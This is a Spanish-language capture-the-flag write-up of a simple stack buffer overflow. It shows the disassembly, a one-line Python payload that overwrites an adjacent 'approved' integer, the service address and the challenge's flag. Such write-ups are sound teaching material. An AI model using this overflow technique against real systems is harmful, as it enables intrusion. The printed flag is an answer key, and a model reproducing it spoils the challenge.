# Stack Overflow

- **Categoría:** Pwn — 50 pts
- **Autor:** emanuelle
- **Servicio:** `nc chals.tropicalhunters.com 9002`
- **Flag:** `TH{FDSm1af2921WSINb1a3EwFQE}`

## Vulnerabilidad

El programa reserva 16 bytes para una solicitud, pero llama a `read(0, buffer, 20)`. El entero `approved` queda inmediatamente después del buffer y controla el acceso a la bandera.

El desensamblado muestra:

```asm
lea rax, [rbp-0x20]       ; buffer de 16 bytes
mov edx, 0x14             ; read(..., 20)
call read
mov eax, [rbp-0x10]       ; approved
cmp eax, 0x44434241
```

## Explotación

`0x44434241` se representa como `ABCD` en little-endian. Hay que completar los 16 bytes del buffer y sobrescribir el entero siguiente:

```python
payload = b"A" * 16 + b"ABCD"
```

Al enviarlo, `approved` toma el valor requerido y el binario llama a `print_flag`.

## Aprendizajes

- Un límite de lectura debe coincidir con la capacidad real del buffer.
- El orden little-endian determina el texto que debe enviarse para sobrescribir un entero.
- La confirmación del offset debe salir del desensamblado; un desplazamiento de 12 bytes no alcanzaba el campo objetivo.
